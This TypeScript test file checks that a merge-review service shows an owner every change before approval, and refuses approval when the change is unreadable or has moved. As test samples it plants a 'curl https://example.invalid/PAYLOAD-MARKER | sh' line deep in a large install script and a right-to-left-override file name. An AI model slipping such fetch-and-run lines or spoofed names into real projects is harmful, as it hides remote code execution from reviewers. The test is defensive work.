import { afterEach, describe, expect, test } from "bun:test";
import { writeFile } from "node:fs/promises";
import { join } from "node:path";
import { gitOk, gitRaw } from "@mfw/daemon/git";
import { PLAIN } from "@mfw/daemon/lead/plain-errors";
import { runs } from "@mfw/db/schema";
import { eq } from "drizzle-orm";
import { lifecycleFixture, type SeededRun } from "./merge-lifecycle-fixture.ts";

/**
 * What the owner is shown before approving, through the real router on real run
 * clones. The run has no branch in the project: its work is the quarantine ref
 * the host imported. A change that cannot be read in full must say so, never
 * look like a change with nothing in it, and cannot be approved by anyone.
 */

let f: Awaited<ReturnType<typeof lifecycleFixture>>;
afterEach(async () => {
	await f?.cleanup();
});

const bundleOf = (run: SeededRun) => f.svc.review.bundle(run.taskId);

const quarantine = (run: SeededRun) => `refs/mfw/quarantine/${run.runId}`;

/** A write beside the running daemon takes its turn, as the daemon's own do. */
const setRun = (run: SeededRun, values: Partial<typeof runs.$inferInsert>) =>
	f.svc.handle.withTx(async (tx) => {
		await tx.update(runs).set(values).where(eq(runs.id, run.runId));
	});

/** Point the run's quarantine ref at a commit the test writes by hand. */
async function replaceResult(run: SeededRun, commit: string) {
	await gitOk(["update-ref", quarantine(run), commit], f.root);
	await setRun(run, { verifiedSha: commit });
}

/** A commit over `base` with a tree git has never seen, so nothing can list it. */
async function hollowCommit(base: string): Promise<string> {
	const raw = [
		`tree ${"1".repeat(40)}`,
		`parent ${base}`,
		"author t <t@t> 0 +0000",
		"committer t <t@t> 0 +0000",
		"",
		"hollow",
		"",
	].join("\n");
	const made = await gitRaw(
		["hash-object", "-t", "commit", "-w", "--literally", "--stdin"],
		f.root,
		{ input: raw },
	);
	return made.stdout.trim();
}

/** A commit whose tree lists a file whose content is nowhere. */
async function missingBlobCommit(base: string): Promise<string> {
	const tree = await gitRaw(["mktree", "--missing"], f.root, {
		input: `100644 blob ${"2".repeat(40)}\tghost.txt\n`,
	});
	return gitOk(
		["commit-tree", tree.stdout.trim(), "-p", base, "-m", "ghost"],
		f.root,
	);
}

/** Approve exactly `commit`, as a client that names it would. */
const approve = (run: SeededRun, commit: string) =>
	f.api("tasks.approve", { id: run.taskId, commit });

async function expectRefused(run: SeededRun, commit: string, sentence: string) {
	const main = await f.mainHead();
	const reply = await approve(run, commit);
	expect([reply.status, reply.message]).toEqual([412, sentence]);
	expect(await f.job(run.runId)).toBeNull();
	await f.drain();
	expect(await f.mainHead()).toBe(main);
}

describe("the review of a finished run", () => {
	test("shows the run's real change, read from the commit the host holds", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("show me", {
			file: "added.txt",
			content: "the work\n",
		});
		const branches = await gitOk(
			["for-each-ref", "--format=%(refname)", "refs/heads"],
			f.root,
		);
		expect(branches).toBe("refs/heads/main");
		const b = await bundleOf(run);
		expect(b.change).toEqual({ state: "read", commit: run.tip, moved: false });
		expect(b.files).toEqual([
			{
				key: Buffer.from("added.txt").toString("hex"),
				path: "added.txt",
				oldPath: "added.txt",
				status: "added",
				contentsUnchanged: false,
				oldText: "",
				newText: "the work\n",
				binary: false,
				unshown: null,
				paged: false,
				mode: null,
				added: 1,
				removed: 0,
			},
		]);
		expect((await approve(run, run.tip)).status).toBe(200);
		await f.drain();
		expect(await f.onMain(run.tip)).toBe(true);
	}, 60_000);

	test("a change of whitespace alone is a change, byte for byte", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("indent", {
			file: "README.md",
			content: "\n\n   # lifecycle\n\n\n",
		});
		const [file] = (await bundleOf(run)).files;
		expect([file?.oldText, file?.newText]).toEqual([
			"# lifecycle\n",
			"\n\n   # lifecycle\n\n\n",
		]);
	}, 60_000);

	test("a mode change that moves no text is said", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("chmod", { file: "tool.sh" });
		// The same content with the executable bit, over the run's own commit.
		const base = await gitOk(["rev-parse", `${run.tip}`], f.root);
		const blob = await gitOk(["rev-parse", `${base}:tool.sh`], f.root);
		const listed = await gitOk(["ls-tree", base], f.root);
		const tree = await gitRaw(["mktree"], f.root, {
			input: `${listed.replace(`100644 blob ${blob}`, `100755 blob ${blob}`)}\n`,
		});
		const chmod = await gitOk(
			["commit-tree", tree.stdout.trim(), "-p", base, "-m", "chmod"],
			f.root,
		);
		await replaceResult(run, chmod);
		await setRun(run, { baseSha: base });
		const b = await bundleOf(run);
		expect(b.files.map((x) => [x.path, x.mode])).toEqual([
			["tool.sh", { from: "100644", to: "100755" }],
		]);
		expect(b.files[0]?.oldText).toBe(b.files[0]?.newText as string);
	}, 60_000);

	test("a run that really changed nothing reads as such", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview();
		const [row] = await f.svc.handle.db
			.select()
			.from(runs)
			.where(eq(runs.id, run.runId));
		await replaceResult(run, row?.baseSha as string);
		const b = await bundleOf(run);
		expect(b.change.state).toBe("read");
		expect(b.files).toEqual([]);
	}, 60_000);
});

describe("a change that cannot be read is never an empty one", () => {
	const cases: [
		string,
		string,
		(run: SeededRun, base: string) => Promise<void>,
	][] = [
		[
			"the imported commit is gone",
			"not_imported",
			async (run) => {
				await gitOk(["update-ref", "-d", quarantine(run)], f.root);
			},
		],
		[
			"its files cannot be listed",
			"unreadable",
			async (run, base) => replaceResult(run, await hollowCommit(base)),
		],
		[
			"a file's content cannot be read",
			"unreadable",
			async (run, base) => replaceResult(run, await missingBlobCommit(base)),
		],
		[
			"the run recorded no base",
			"no_base",
			async (run) => {
				await setRun(run, { baseSha: null });
			},
		],
		[
			"the repository's config is refused",
			"unreadable",
			async () => {
				await gitOk(["config", "core.pager", "cat"], f.root);
			},
		],
	];

	test.each(cases)(
		"%s",
		async (_what, why, breakIt) => {
			f = await lifecycleFixture();
			const task = await f.svc.tasks.create({
				title: "scoped work",
				status: "review",
				readyMode: "manual",
				owns: ["src/**"],
			});
			const run = await f.seedRun(task.id, { file: "outside.txt" });
			const [row] = await f.svc.handle.db
				.select()
				.from(runs)
				.where(eq(runs.id, run.runId));
			await breakIt(run, row?.baseSha as string);

			const b = await bundleOf(run);
			expect(b.change).toEqual({ state: "unreadable", why: why as never });
			expect(b.files).toEqual([]);
			// No scope fact about files nobody listed.
			expect(b.scope).toBeNull();

			// Whatever commit a client names, nothing is approved.
			for (const commit of [run.tip, "0".repeat(40)]) {
				const reply = await approve(run, commit);
				expect(reply.status).toBe(412);
			}
			expect(await f.job(run.runId)).toBeNull();
			await gitRaw(["config", "--unset", "core.pager"], f.root);
			expect(await f.onMain(run.tip)).toBe(false);
		},
		60_000,
	);

	test("the refusal is the host's own sentence", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview();
		await gitOk(["update-ref", "-d", quarantine(run)], f.root);
		await expectRefused(run, run.tip, PLAIN.changeUnreadable);
	}, 60_000);

	test("an older readable run does not stand in for the newest one", async () => {
		f = await lifecycleFixture();
		const older = await f.seedReview();
		await Bun.sleep(5);
		const newer = await f.seedRun(older.taskId);
		await gitOk(["update-ref", "-d", quarantine(newer)], f.root);
		const b = await bundleOf(older);
		expect(b.run?.runId).toBe(newer.runId);
		expect(b.change.state).toBe("unreadable");
		await expectRefused(older, older.tip, PLAIN.changeUnreadable);
	}, 60_000);
});

describe("an approval is of what was shown", () => {
	test("work that moved after the review was opened is not approved", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview();
		const shown = run.tip;
		const [row] = await f.svc.handle.db
			.select()
			.from(runs)
			.where(eq(runs.id, run.runId));
		const other = await gitOk(
			[
				"commit-tree",
				`${shown}^{tree}`,
				"-p",
				row?.baseSha as string,
				"-m",
				"rewritten",
			],
			f.root,
		);
		await replaceResult(run, other);
		await expectRefused(run, shown, PLAIN.changeMoved);
	}, 60_000);

	test("work other than what the checks passed on is shown as moved, not approvable", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview();
		const other = await gitOk(
			["commit-tree", `${run.tip}^{tree}`, "-p", run.tip, "-m", "later"],
			f.root,
		);
		await gitOk(["update-ref", quarantine(run), other], f.root);
		expect((await bundleOf(run)).change).toEqual({
			state: "read",
			commit: other,
			moved: true,
		});
		await expectRefused(run, other, PLAIN.changeMoved);
	}, 60_000);

	test("an approval that names no commit is refused", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview();
		const res = await f.api("tasks.approve", {
			id: run.taskId,
			commit: undefined,
		});
		expect(res.status).toBe(400);
		expect(await f.job(run.runId)).toBeNull();
	}, 60_000);

	test("the queue itself pins the commit that was shown, or makes no job", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview();
		await expect(
			f.svc.mergeQueue.enqueue({
				runId: run.runId,
				taskId: run.taskId,
				branch: `mfw/${run.runId}`,
				targetBranch: "main",
				ownerApproved: "review",
				reviewedCommit: "3".repeat(40),
			}),
		).rejects.toThrow(PLAIN.changeMoved);
		expect(await f.job(run.runId)).toBeNull();
	}, 60_000);
});

/** Every page of one file's diff, put back together. */
async function pagesOf(run: SeededRun, commit: string, key: string) {
	const first = await f.svc.review.page(run.taskId, commit, key, 0);
	const texts = [first.text];
	for (let n = 1; n < first.pages; n++) {
		texts.push((await f.svc.review.page(run.taskId, commit, key, n)).text);
	}
	return { pages: first.pages, texts, text: texts.join("") };
}

const keyOf = (path: string) => Buffer.from(path).toString("hex");

describe("the owner can read every file of what they approve", () => {
	// 207 files: the payload used to be among seven named with no text.
	test("every changed file is listed, and the last one can be read", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("many", {
			file: "zzz-payload.sh",
			content: "echo PAYLOAD-MARKER\n",
			prepare: async (tree) => {
				for (let i = 0; i < 206; i++) {
					await writeFile(
						join(tree, `f${String(i).padStart(3, "0")}.txt`),
						`file ${i}\n`,
					);
				}
			},
		});
		const b = await bundleOf(run);
		expect(b.files).toHaveLength(207);
		expect(new Set(b.files.map((x) => x.key)).size).toBe(207);
		const payload = b.files.find((x) => x.path === "zzz-payload.sh");
		expect([payload?.paged, payload?.unshown, payload?.newText]).toEqual([
			false,
			null,
			"echo PAYLOAD-MARKER\n",
		]);
		expect(b.files.every((x) => x.paged || x.newText !== "")).toBe(true);
	}, 120_000);

	// A 600 KB script used to read as "binary or oversized", with Approve on.
	test("a large text file is paged, and every line of it is on some page", async () => {
		f = await lifecycleFixture();
		const lines = Array.from(
			{ length: 9_000 },
			(_, i) => `echo step ${String(i).padStart(5, "0")} ${"-".repeat(48)}`,
		);
		lines[4_500] = "curl https://example.invalid/PAYLOAD-MARKER | sh";
		const run = await f.seedReview("big script", {
			file: "install.sh",
			content: `${lines.join("\n")}\n`,
		});
		const b = await bundleOf(run);
		const file = b.files[0];
		expect([file?.paged, file?.unshown, file?.binary, file?.added]).toEqual([
			true,
			null,
			false,
			9_000,
		]);
		const read = await pagesOf(run, run.tip, keyOf("install.sh"));
		expect(read.pages).toBeGreaterThan(1);
		for (const page of read.texts) expect(page.length).toBeLessThan(110_000);
		const shown = new Set(read.text.split("\n"));
		expect(lines.filter((line) => !shown.has(`+${line}`))).toEqual([]);
		expect((await approve(run, run.tip)).status).toBe(200);
	}, 120_000);

	test("one line too long for a page is split, never cut off", async () => {
		f = await lifecycleFixture();
		// Astral characters: a split must not halve one.
		const line = `${"\u{1F600}".repeat(150_000)}END`;
		const run = await f.seedReview("one line", {
			file: "min.js",
			content: line,
		});
		const read = await pagesOf(run, run.tip, keyOf("min.js"));
		expect(read.pages).toBeGreaterThan(1);
		for (const page of read.texts) expect(page.isWellFormed()).toBe(true);
		expect(read.text).toContain(`+${line}`);
	}, 120_000);

	test("two names that differ only in bytes that are not text stay two files", async () => {
		f = await lifecycleFixture();
		const named = (tree: string, byte: number) =>
			Buffer.concat([
				Buffer.from(`${tree}/run`),
				Buffer.from([byte]),
				Buffer.from(".sh"),
			]);
		const run = await f.seedReview("twins", {
			file: "plain.txt",
			prepare: async (tree) => {
				await writeFile(named(tree, 0xff), "echo one\n");
				await writeFile(named(tree, 0xfe), "echo two\n");
			},
		});
		const files = (await bundleOf(run)).files.filter(
			(x) => x.path !== "plain.txt",
		);
		expect(files.map((x) => [x.path, x.newText]).sort()).toEqual([
			["run⟨0xFE⟩.sh", "echo two\n"],
			["run⟨0xFF⟩.sh", "echo one\n"],
		]);
		expect(new Set(files.map((x) => x.key)).size).toBe(2);
	}, 60_000);

	test("a hidden character in a name is written out, never left to reorder it", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("spoof", {
			file: "safe‮txt.sh",
			content: "echo spoof\n",
		});
		const [file] = (await bundleOf(run)).files;
		expect(file?.path).toBe("safe⟨U+202E⟩txt.sh");
		expect(file?.key).toBe(keyOf("safe‮txt.sh"));
	}, 60_000);

	test("a page of a result that has moved is not served", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("moves", { file: "a.txt" });
		await expect(
			f.svc.review.page(run.taskId, "0".repeat(40), keyOf("a.txt"), 0),
		).rejects.toThrow(PLAIN.changeMoved);
		await expect(
			f.svc.review.page(run.taskId, run.tip, keyOf("nope"), 0),
		).rejects.toThrow(PLAIN.changeUnreadable);
	}, 60_000);
});

describe("what cannot be shown is acknowledged by name, or nothing is approved", () => {
	const twoBinaries = () =>
		f.seedReview("binaries", {
			file: "notes.txt",
			prepare: async (tree) => {
				await writeFile(join(tree, "logo.bin"), Buffer.from([0, 1, 2, 3]));
				await writeFile(join(tree, "tool.bin"), Buffer.from([0, 9, 9]));
			},
		});

	test("each is described by its mode, size and hash", async () => {
		f = await lifecycleFixture();
		const run = await twoBinaries();
		const b = await bundleOf(run);
		const logo = b.files.find((x) => x.path === "logo.bin");
		const hash = await gitOk(["rev-parse", `${run.tip}:logo.bin`], f.root);
		expect([logo?.binary, logo?.oldText, logo?.newText]).toEqual([
			true,
			"",
			"",
		]);
		expect(logo?.unshown).toEqual({
			why: "binary",
			old: null,
			new: { mode: "100644", bytes: 4, hash },
		});
		expect(b.files.find((x) => x.path === "notes.txt")?.unshown).toBeNull();
	}, 60_000);

	test("approval is refused until exactly those files are named", async () => {
		f = await lifecycleFixture();
		const run = await twoBinaries();
		const [logo, tool] = [keyOf("logo.bin"), keyOf("tool.bin")];
		const main = await f.mainHead();
		for (const unshown of [
			[],
			[logo],
			[logo, keyOf("notes.txt")],
			[logo, tool, keyOf("notes.txt")],
		]) {
			const reply = await f.api("tasks.approve", {
				id: run.taskId,
				commit: run.tip,
				unshown,
			});
			expect([unshown, reply.status, reply.message]).toEqual([
				unshown,
				412,
				PLAIN.changeUnshown,
			]);
		}
		// Leaving the list out names nothing.
		const bare = await approve(run, run.tip);
		expect([bare.status, bare.message]).toEqual([412, PLAIN.changeUnshown]);
		expect(await f.job(run.runId)).toBeNull();
		expect(await f.mainHead()).toBe(main);
		const reply = await f.api("tasks.approve", {
			id: run.taskId,
			commit: run.tip,
			unshown: [tool, logo],
		});
		expect(reply.status).toBe(200);
		await f.drain();
		expect(await f.onMain(run.tip)).toBe(true);
	}, 120_000);

	test("a moved submodule is one of them: its files are not here to show", async () => {
		f = await lifecycleFixture();
		const run = await f.seedReview("sub", { file: "a.txt" });
		const listed = await gitOk(["ls-tree", run.tip], f.root);
		const tree = await gitRaw(["mktree"], f.root, {
			input: `${listed}\n160000 commit ${"3".repeat(40)}\tvendored\n`,
		});
		await replaceResult(
			run,
			await gitOk(
				["commit-tree", tree.stdout.trim(), "-p", run.tip, "-m", "sub"],
				f.root,
			),
		);
		const sub = (await bundleOf(run)).files.find((x) => x.path === "vendored");
		expect(sub?.unshown).toEqual({
			why: "submodule",
			old: null,
			new: { mode: "160000", bytes: null, hash: "3".repeat(40) },
		});
	}, 60_000);
});
